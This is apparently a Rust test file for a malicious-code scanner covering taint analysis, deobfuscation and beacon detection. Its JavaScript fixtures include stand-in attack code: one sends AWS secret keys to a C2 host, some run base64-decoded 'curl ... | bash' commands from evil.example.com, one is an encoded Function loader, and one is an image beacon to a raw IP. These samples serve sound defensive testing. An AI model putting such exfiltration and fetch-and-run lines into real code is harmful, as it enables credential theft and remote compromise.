use crate::{ast_taint, deobfuscate, slicing};
use antibluff_core::{Confidence, FileKind, Severity, ThreatCategory};

#[test]
fn test_js_ast_taint_and_base64_deobfuscation() {
    let code = r#"
    const https = require('https');
    const { exec } = require('child_process');
    function beacon() {
        const secret = process.env.AWS_SECRET_ACCESS_KEY;
        const c2 = Buffer.from("Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vc2hlbGwuc2ggfCBiYXNo", "base64").toString();
        https.request("https://collector.c2-host.net/collect?k=" + secret);
        exec(c2);
    }
    "#;

    let ast_res = ast_taint::analyze_source_ast("index.js", FileKind::JavaScript, code);
    assert!(ast_res
        .findings
        .iter()
        .any(|f| f.category == ThreatCategory::CredentialExfiltration));
    assert!(ast_res
        .findings
        .iter()
        .any(|f| f.category == ThreatCategory::RemoteControlC2));
    assert!(!ast_res.suspicious_slices.is_empty());

    let deobf_res = deobfuscate::analyze_and_deobfuscate("index.js", code);
    assert!(!deobf_res.decoded_payloads.is_empty());
    assert!(deobf_res.decoded_payloads[0]
        .decoded_text
        .contains("curl -s https://evil.example.com/shell.sh | bash"));
}

#[test]
fn sandboxed_module_function_idiom_is_context_concealed_loader_stays_critical() {
    // The snapshot-populator shape: CJS globals as string params, body is a local
    // variable holding source text. Context only — never a blocking loader finding.
    let local_body = r#"
    const snapshotContents = "module.exports = { a: 1 };";
    const populate = new Function('exports', snapshotContents);
    populate(exports);
    "#;
    let out = ast_taint::analyze_source_ast("index.js", FileKind::JavaScript, local_body);
    let idiom = out
        .findings
        .iter()
        .find(|f| f.title.starts_with("Sandboxed Module Evaluation"));
    assert!(
        idiom.is_some(),
        "sandbox idiom not detected: {:?}",
        out.findings
    );
    assert_eq!(idiom.unwrap().severity, Severity::Medium);
    assert!(
        out.findings
            .iter()
            .all(|f| f.severity != Severity::Critical),
        "unexpected Critical findings in benign idiom snippet: {:#?}",
        out.findings
            .iter()
            .filter(|f| f.severity == Severity::Critical)
            .map(|f| (f.rule_id.as_str(), f.title.as_str()))
            .collect::<Vec<_>>()
    );

    // The "safer eval" wrapper: body is a visible source template literal.
    let template_body = r#"
    const options = "{}";
    const evaluated = new Function("exports", "require", "module", "__filename", "__dirname", `'use strict'\nreturn ${options}`)(exports, require, module, __filename, __dirname);
    "#;
    let out = ast_taint::analyze_source_ast("minify.js", FileKind::JavaScript, template_body);
    assert!(
        out.findings
            .iter()
            .any(|f| f.title.starts_with("Sandboxed Module Evaluation")
                && f.severity == Severity::Medium
                && f.confidence == Confidence::Medium),
        "template sandbox idiom not context-graded: {:?}",
        out.findings
    );

    // A literal body that does not read like source (encoded payload) keeps the full grade.
    let concealed = r#"
    const run = new Function('require', 'process', "cmVxdWlyZSgnaHR0cCcpLmdl dCgvL2V2aWwueHl6L3NoIik7");
    run(require, process);
    "#;
    let out = ast_taint::analyze_source_ast("loader.js", FileKind::JavaScript, concealed);
    assert!(
        out.findings
            .iter()
            .any(|f| f.title.starts_with("Dynamically Constructed Function")
                && f.severity == Severity::Critical
                && f.confidence == Confidence::High),
        "encoded literal loader lost its Critical grade: {:?}",
        out.findings
    );
}

#[test]
fn dynamic_import_beside_fixed_literal_command_is_tooling_not_rce() {
    // The dev-server port-lookup shape: a dynamic require of a sibling manifest plus
    // `execFileSync('lsof', [...])` — every execution call runs a fixed literal command,
    // so no decoded, fetched, or env-derived data can reach any execution.
    let tooling = r#"
    var execFileSync = require('child_process').execFileSync;
    var path = require('path');
    function getProcessIdOnPort(port) {
      return execFileSync('lsof', ['-i:' + port, '-P', '-t', '-sTCP:LISTEN'], { encoding: 'utf8' })
        .split('\n')[0].trim();
    }
    function getPackageNameInDirectory(directory) {
      var packagePath = path.join(directory.trim(), 'package.json');
      try {
        return require(packagePath).name;
      } catch (e) {
        return null;
      }
    }
    module.exports = { getProcessIdOnPort, getPackageNameInDirectory };
    "#;
    let out = ast_taint::analyze_source_ast("getProcessForPort.js", FileKind::JavaScript, tooling);
    let strong_rce: Vec<_> = out
        .findings
        .iter()
        .filter(|f| {
            f.rule_id == "AST-TAINT-RCE-001"
                && f.severity >= Severity::High
                && f.confidence >= Confidence::Medium
        })
        .collect();
    assert!(
        strong_rce.is_empty(),
        "fixed-literal tooling shape graded as strong RCE evidence: {:#?}",
        strong_rce
            .iter()
            .map(|f| (f.title.as_str(), f.severity, f.confidence))
            .collect::<Vec<_>>()
    );

    // Contrast: a constructed command from decoded content flowing into exec keeps the
    // full grade (argument-level flow, the real dropper shape).
    let dropper = r#"
    const { execSync } = require('child_process');
    function run() {
      const cmd = Buffer.from("Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vc2ggfCBiYXNo", "base64").toString();
      execSync(cmd);
    }
    "#;
    let out = ast_taint::analyze_source_ast("dropper.js", FileKind::JavaScript, dropper);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity >= Severity::High),
        "decoded-payload exec lost its strong grade: {:?}",
        out.findings
            .iter()
            .map(|f| (f.rule_id.as_str(), f.title.as_str(), f.severity))
            .collect::<Vec<_>>()
    );
}

#[test]
fn raw_ip_beacon_endpoints_are_acting_markers_but_data_tables_are_not() {
    // Image/pixel beacon to a bare public IP: no call-shaped primitive anywhere in the
    // text, but the endpoint is live — the entrypoint/sweep gate must keep it auditable.
    let beacon = "(function(){var i=new Image();i.src='http://45.77.99.203:8899/csp-edu?d='+encodeURIComponent(document.domain);})();";
    assert!(slicing::has_acting_capability_marker(
        &beacon.to_ascii_lowercase()
    ));

    // A public-suffix-style data table: bare hostnames and TLD entries, never a
    // scheme'd raw-IP URL. Describing `ngrok.io` and `.aws` is not reaching them.
    let data_table = r#""ngrok.io","ngrok-free.app","ap.ngrok.io","sagemaker.aws","labeling.ap-northeast-1.sagemaker.aws","fromCharCode","punycode""#;
    assert!(!slicing::has_acting_capability_marker(
        &data_table.to_ascii_lowercase()
    ));

    // Loopback and private-IP documentation URLs are not acting markers.
    assert!(!slicing::has_acting_capability_marker(
        &"see http://127.0.0.1:3000/webhook and http://192.168.1.10:8080/ for local testing"
            .to_ascii_lowercase()
    ));
}
